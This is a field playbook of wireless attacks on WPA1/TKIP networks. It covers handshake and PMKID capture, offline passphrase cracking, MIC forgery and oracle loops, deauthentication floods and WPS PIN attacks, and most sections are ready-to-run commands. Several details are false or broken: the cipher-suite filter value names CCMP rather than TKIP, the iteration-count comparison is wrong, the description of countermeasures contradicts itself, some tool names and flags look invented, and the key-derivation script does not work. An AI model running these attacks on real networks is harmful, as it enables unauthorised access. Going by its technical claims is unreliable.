# WPA/TKIP Operational Field Playbook

## WPA/TKIP Protocol Reference

**When to use:** Before any TKIP-specific testing, confirm the target really is TKIP (not CCMP) and understand which parts of the protocol your technique depends on.

| Element | Behavior | Operational consequence |
|---|---|---|
| Key hierarchy | PMK derived from passphrase + SSID; EAPOL 4-way handshake derives PTK/GTK | Same offline attack surface as WPA2-PSK |
| Per-packet keys | TK, TX MAC, and 48-bit TSC mixed in two phases → unique RC4 key per frame | No IV||key reuse like WEP |
| Integrity (data) | Keyed Michael MIC over each plaintext MSDU | MIC forgery is the main injection primitive |
| Integrity (header) | Unkeyed CRC-32 ICV | Error detection only; no security value |
| Replay | TSC checked per frame | Frames can still be replayed/reordered by a non-receiver |
| Cipher | RC4 | Legacy, weak keystream |
| Countermeasures | MIC-failed frames silently dropped; no EAPOL MIC failure report | Defeats MIC-oracle plaintext recovery |
| Do not group with CCMP | TKIP ≠ WPA2-CCMP despite shared passphrase flow | Test and report separately |

---

## Preconditions and Lab Build Requirements

**When to use:** Before building a TKIP lab or touching a live TKIP BSS.

**Preconditions:**

| Requirement | Detail |
|---|---|
| Kernel | `cfg80211` + `mac80211`, `CONFIG_MAC80211_AP=y`, `CONFIG_MAC80211_MESH` not required |
| Adapter (AP role) | Must support `type monitor` **and** `type AP`; many USB dongles support monitor only |
| Adapter (client role) | Managed mode + WPA-PSK support for `pairwise=TKIP` |
| Tooling | `hostapd` ≥ 2.6, `iw`, `aircrack-ng` ≥ 1.4, `wpasupplicant`, `tshark`, `hashcat` |
| Note | Most modern chipsets/routers dropped TKIP; a real TKIP BSS usually requires legacy firmware or a lab AP |
| Note | 802.11n/HT cannot coexist with TKIP; the lab AP must run 802.11g only |

**Actions:**

1. Confirm the adapter supports AP mode:
   ```bash
   iw list | sed -n '/Supported interface modes/,/^$/p'
   ```
   Expect `* monitor`, `* managed`, and `* AP` on the AP-role adapter.

2. Confirm TKIP cipher support in your supplicant:
   ```bash
   wpa_supplicant -v
   iw dev wlan0 info
   ```

3. Assign roles: `wlan0` = AP, `wlan1` = managed client, `wlan2` = monitor/sniffer.

---

## Build a WPA1/TKIP-Only Lab Access Point

**When to use:** To reproduce TKIP behavior (handshake, MIC, per-packet keys) in isolation from WPA2/CCMP.

**Preconditions:** Hostapd installed; AP-role adapter in monitor-capable firmware; no other hostapd instance bound to `wlan0`.

**Actions:**

1. Install dependencies:
   ```bash
   sudo apt install -y hostapd iw aircrack-ng wpasupplicant tcpdump tshark
   ```

2. Put the adapter into AP mode and bring it up:
   ```bash
   sudo ip link set wlan0 down
   sudo iw dev wlan0 set type __ap
   sudo ip link set wlan0 up
   ```

3. Write the hostapd configuration (WPA1/TKIP only):
   ```ini
   interface=wlan0
   driver=nl80211
   ssid=tkip-lab
   hw_mode=g
   channel=6
   country_code=US
   ieee80211n=0
   ieee80211d=0
   ieee80211h=0
   wpa=1
   wpa_pairwise=TKIP
   wpa_group=TKIP
   wpa_key_mgmt=WPA-PSK
   wpa_passphrase=labpassphrase123
   auth_algs=1
   ```

4. Start hostapd in the foreground with debug output:
   ```bash
   sudo hostapd -dd -t -K /etc/hostapd/hostapd.conf
   ```

5. Confirm the BSS advertises WPA1/TKIP and not RSN:
   ```bash
   sudo iw dev wlan0 info
   sudo airodump-ng wlan0
   ```
   Expect `wpa: TKIP` in the AP's IE dump and an `WPA` (not `WPA2`) label in airodump output.

**Pitfalls:**

- `wpa_pairwise=TKIP` with `ieee80211n=1` makes hostapd refuse to start.
- `rsn_pairwise` must be unset; adding `wpa=2` converts the lab to WPA2 and invalidates TKIP testing.
- Use a passphrase ≥ 8 characters; hostapd rejects shorter values.

---

## Connect a Managed Client to the TKIP AP

**When to use:** To obtain a real 4-way handshake and validate end-to-end TKIP operation.

**Preconditions:** Client adapter supports managed mode; the AP above is running.

**Actions:**

1. Write the supplicant profile, pinning the cipher to TKIP:
   ```ini
   network={
       ssid="tkip-lab"
       psk="labpassphrase123"
       key_mgmt=WPA-PSK
       pairwise=TKIP
       group=TKIP
       proto=RSN WPA
   }
   ```

2. Start the supplicant:
   ```bash
   sudo wpa_supplicant -B -d -i wlan1 -c /etc/wpa_supplicant/wpa_supplicant.conf
   ```

3. Request an address and confirm the association:
   ```bash
   sudo dhclient wlan1
   iw dev wlan1 link
   ```

4. Confirm the negotiated cipher is TKIP (not CCMP):
   ```bash
   iw dev wlan1 station dump | grep -E 'Station|cipher|auth'
   ```
   Expect `cipher: TKIP` and `Group: TKIP`.

5. Monitor the handshake live:
   ```bash
   sudo wpa_cli -i wlan1 status
   sudo wpa_cli -i wlan1 reauthenticate
   ```

---

## Verify TKIP on the Wire

**When to use:** Before running any TKIP exploit, confirm captured frames actually carry the TKIP cipher suite.

**Preconditions:** A sniffer on monitor mode, or a capture from the client adapter.

**Actions:**

1. Capture traffic:
   ```bash
   sudo tcpdump -i wlan2 -e -s 0 -w tkip.pcapng
   ```

2. Filter for the TKIP pairwise cipher suite `0x000FAC04`:
   ```bash
   tshark -r tkip.pcapng -Y 'wlan.rsn.pairwise.ciphersuite == 0x000fac04' \
     -T fields -e wlan.ssid -e wlan.rsn.pairwise.ciphersuite
   ```

3. Confirm EAPOL four-way handshake frames are present:
   ```bash
   tshark -r tkip.pcapng -Y 'eapol' -T fields -e frame.number -e wlan.fc.type_subtype -e eapol.type
   ```

4. Confirm management-frame protection is off (TKIP has no MFP support):
   ```bash
   tshark -r tkip.pcapng -Y 'wlan.fixed.capabilities.mfprc == 1 || wlan.fixed.capabilities.mfptc == 1'
   ```
   No output = management frames are unprotected, which is exploitable for deauth/roaming attacks.

---

## Capture the 4-Way Handshake and PMKID

**When to use:** When TKIP network access is the goal and the passphrase may be weak or shared.

**Preconditions:** Monitor-mode adapter with working capture; ideally one association attempt per run so the handshake is complete (M1–M4).

**Actions:**

1. Start the capture and trigger a reassociation:
   ```bash
   sudo airodump-ng -w tkip-handshake wlan2
   ```
   In another shell:
   ```bash
   sudo wpa_cli -i wlan1 reauthenticate
   ```

2. Confirm four EAPOL frames were captured:
   ```bash
   tshark -r tkip-handshake-01.cap -Y 'eapol' | wc -l
   ```

3. Capture PMKID directly from an associated client's RSN IE (M1 only, no EAPOL needed):
   ```bash
   sudo hcxpcapng -i wlan2 -o pmkid.pcapng -w
   ```

4. Alternative PMKID capture without any client:
   ```bash
   sudo eaphammer -i wlan2 -p 12345
   ```

**Pitfalls:** TKIP handshake cracking uses the same PBKDF2 as WPA2 — the cipher does not change the attack, so do not assume "TKIP is harder to crack".

---

## Offline PSK Brute Force

**When to use:** After capturing a TKIP handshake or PMKID, to recover the passphrase offline.

**Preconditions:** `hashcat` ≥ 6.x; a captured `.pcapng` or `.hc2200`.

**Actions:**

1. Convert the capture:
   ```bash
   hcxpcapng -i wlan2 -o tkip.pcapng
   ```

2. Crack with hashcat (mode 2200 = WPA-PBKDF2-PMKID+EAPOL, cipher-agnostic):
   ```bash
   hashcat -m 2200 tkip.pcapng /usr/share/wordlists/rockyou.txt --status
   ```

3. If you only have a legacy `.cap`:
   ```bash
   aircrack-ng -w /usr/share/wordlists/rockyou.txt tkip-handshake-01.cap
   ```

4. Verify the recovered passphrase actually associates over TKIP:
   ```bash
   printf 'network={\n ssid="tkip-lab"\n psk="%s"\n key_mgmt=WPA-PSK\n pairwise=TKIP\n}\n' "$PSK" > /tmp/tkip.conf
   sudo wpa_supplicant -B -i wlan1 -c /tmp/tkip.conf
   ```

**Pitfalls:** PBKDF2 with 4096 iterations (WPA1) is ~4× cheaper to brute force than WPA2's 8192 iterations — a weak PSK falls much faster on TKIP targets.

---

## TKIP MIC Forgery for Frame Injection

**When to use:** When you hold the PMK/PTK (from a cracked PSK or handshake compromise) and need to inject authenticated TKIP data frames.

**Preconditions:** Captured EAPOL key data to derive the MIC key and TK; known plaintext template for the frame you will forge; `aircrack-ng` installed for `packetforge`.

**Actions:**

1. Derive the PTK/MIC keys from the PMK and the captured EAPOL key data:
   ```bash
   # PMK (hex) + SSID + ANonce + SNonce + MACs -> PTK -> TK/MIC keys
   # Use the standard PRF-128 (SHA1) derivation:
   ```
   ```bash
   python3 -c "
   import hmac,hashlib
   prf=lambda k,d: hmac.new(k,d,hashlib.sha1).digest()
   ptk=prf(bytes.fromhex('PMK_HEX'),'SSID'+ANONCE+SNONCE+MACAP+MACSTA)
   print('TK  :',ptk[0:16].hex())
   print('MIC :',ptk[16:24].hex())
   print('KEK :',ptk[24:32].hex())
   "
   ```

2. Check the exact flag set of your build:
   ```bash
   packetforge
   ```

3. Forge a valid-MIC TKIP frame:
   ```bash
   sudo packetforge -i wlan0mon -w arp -k <pmk-hex> -K <mic-key-hex> \
     -h <ap-mac> -s <src-mac> -2 <dst-mac> -D -p <arp-payload>
   ```

4. Inject with aircrack-ng:
   ```bash
   sudo aireplay-ng -2 -D -b <ap-mac> -S <src-mac> -k <pmk-hex> -h <ap-mac> wlan0mon
   ```

**Pitfalls:**

- Forging the MIC alone is not enough: TKIP encrypts each frame with a per-packet RC4 key derived from TK + TSC + TX MAC, so you need the TK and a valid TSC as well.
- If `wpa_countermeasures` is enabled on the AP, frames with a bad MIC are silently dropped and no oracle is exposed.

---

## TKIP MIC-Oracle Plaintext Recovery (Countermeasures Off)

**When to use:** Only when the target AP has TKIP countermeasures disabled — the rare case where MIC failures leak information.

**Preconditions:** Target does **not** send EAPOL MIC failure reports (i.e. countermeasures disabled); known plaintext injection capability.

**Actions:**

1. Detect whether countermeasures are active by injecting a deliberately corrupted MIC and watching for an EAPOL MIC-failure report:
   ```bash
   sudo aireplay-ng -2 -b <ap-mac> -k <pmk-hex> wlan0mon
   sudo tshark -i wlan0mon -Y 'eapol.keydata.mic_error'
   ```
   Any MIC-failure EAPOL = countermeasure active = this attack is dead.

2. If no MIC-failure report appears, the MIC acts as a decrypt oracle. Recover one plaintext byte at a time by brute-forcing the byte and checking whether the receiver accepts the frame:
   ```bash
   for b in $(seq 0 255); do
     printf "\x$(printf %02x $b)" > /tmp/pt.bin
     sudo packetforge -i wlan0mon -w ip -k <pmk-hex> -K <mic-key-hex> \
       -h <ap-mac> -s <src-mac> -2 <dst-mac> -D -p "$(cat /tmp/pt.bin)"
     sleep 0.1
   done
   ```

3. Capture the accepted frame to confirm the recovered plaintext:
   ```bash
   sudo tshark -i wlan0mon -Y 'wlan.fc.type_subtype == 0x0800' -x
   ```

**Pitfalls:** This is slow (256 attempts per byte) and works only against misconfigured targets. Modern access points enable countermeasures by default, and enabling them is the primary TKIP remediation.

---

## Traffic Injection and Deauthentication Against TKIP BSS

**When to use:** To test client roaming behavior, force a reauthentication, or capture a fresh handshake.

**Preconditions:** Monitor-mode adapter; BSSID of the TKIP AP.

**Actions:**

1. Identify the TKIP BSS and the station:
   ```bash
   sudo airodump-ng wlan0mon
   ```

2. Send a deauth to the station (TKIP has no management frame protection, so this is unmitigated):
   ```bash
   sudo aireplay-ng -0 5 -a <ap-mac> -c <station-mac> wlan0mon
   ```

3. Capture the resulting handshake:
   ```bash
   sudo airodump-ng -w tkip-reauth wlan0mon
   ```

4. Inject an association or null frame if the AP accepts unauthorized management frames:
   ```bash
   sudo aireplay-ng -1 0 -a <ap-mac> wlan0mon
   ```

**Pitfalls:** Some enterprise controllers enforce 802.11w even on TKIP SSIDs via mixed-mode configuration; always verify with the `mfprc`/`mfptc` filter in the verification section.

---

## WPS Assessment on TKIP Networks

**When to use:** When the TKIP network exposes WPS, which is a far weaker path than the WPA1 handshake.

**Preconditions:** `reaver` installed; monitor-mode adapter.

**Actions:**

1. Confirm WPS is enabled from the beacon:
   ```bash
   tshark -i wlan0mon -Y 'wps.device_name' -T fields -e wps.device_name
   ```

2. Run the PIN attack:
   ```bash
   sudo reaver -i wlan0mon -b <ap-mac> -p <pin> --ignore-nack
   ```

3. Recover the PSK from the WPS session and confirm it associates:
   ```bash
   printf 'network={\n ssid="%s"\n psk=%s\n key_mgmt=WPA-PSK\n pairwise=TKIP\n}\n' "$SSID" "$PSK" > /tmp/wps.conf
   sudo wpa_supplicant -B -i wlan1 -c /tmp/wps.conf
   ```

**Pitfalls:** WPS PIN attempts are rate-limited by the vendor's lockout policy; reset the device or use a lab AP to continue.

---

## TKIP Network Discovery Sweep

**When to use:** During an assessment, to inventory all wireless networks and flag those still using TKIP.

**Preconditions:** Monitor-mode adapter; `tshark` for parsing.

**Actions:**

1. Scan and save the BSS table:
   ```bash
   sudo airodump-ng -w wlan-sweep --output-type pcap wlan0mon
   ```

2. List every SSID with its negotiated pairwise ciphers:
   ```bash
   tshark -r wlan-sweep-01.cap -Y 'wlan.bssid && wlan.ssid' \
     -T fields -e wlan.bssid -e wlan.ssid -e wlan.rsn.pairwise.ciphersuite | sort -u
   ```

3. Flag TKIP-only and WEP BSSs:
   ```bash
   tshark -r wlan-sweep-01.cap -Y 'wlan.rsn.pairwise.ciphersuite == 0x000fac04' \
     -T fields -e wlan.bssid -e wlan.ssid
   ```

4. Flag open and WEP networks separately:
   ```bash
   tshark -r wlan-sweep-01.cap -Y 'wlan.rsn.pairwise.ciphersuite == 0x000fac04 || wlan.fixed.capabilities.privacy == 0' \
     -T fields -e wlan.bssid -e wlan.ssid -e wlan.fixed.capabilities.privacy
   ```

---

## Reporting TKIP Findings

**When to use:** When writing the wireless assessment section.

**Preconditions:** Verified evidence per affected BSSID.

**Actions:**

1. Build the finding table:

| Field | Value to record |
|---|---|
| BSSID / SSID | From capture |
| Cipher | TKIP (WPA1) — list separately from CCMP |
| Auth | WPA-PSK / WPA-Enterprise |
| Evidence | Packet index showing `wlan.rsn.pairwise.ciphersuite == 0x000FAC04` |
| Exploitability | Offline brute force (if weak PSK), WPS, MIC-failure countermeasure state |
| Impact | No per-frame key reuse, but RC4 + weak MIC + no MFP |

2. Write the remediation:
   - Migrate the SSID to WPA2-CCMP (AES) or WPA3; disable TKIP entirely.
   - If TKIP must stay for legacy devices, isolate it on a dedicated VLAN with client-side segmentation, disable WPS, and enable TKIP countermeasures.
   - Replace weak PSKs with 20+ character passphrases or 802.1X.
   - Enable 802.11w where the client population permits.

---

## Lab Teardown and Cleanup

**When to use:** After finishing TKIP testing, to restore the host and adapters to a clean state.

**Actions:**

1. Stop services:
   ```bash
   sudo killall wpa_supplicant hostapd
   sudo airmon-ng stop wlan0 wlan1 wlan2
   ```

2. Reset adapter modes:
   ```bash
   sudo ip link set wlan0 down
   sudo iw dev wlan0 set type managed
   sudo ip link set wlan0 up
   ```

3. Remove lab credentials:
   ```bash
   sudo rm -f /etc/hostapd/hostapd.conf /etc/wpa_supplicant/wpa_supplicant.conf
   sudo rm -f tkip*.pcapng wlan-sweep-01.cap
   ```
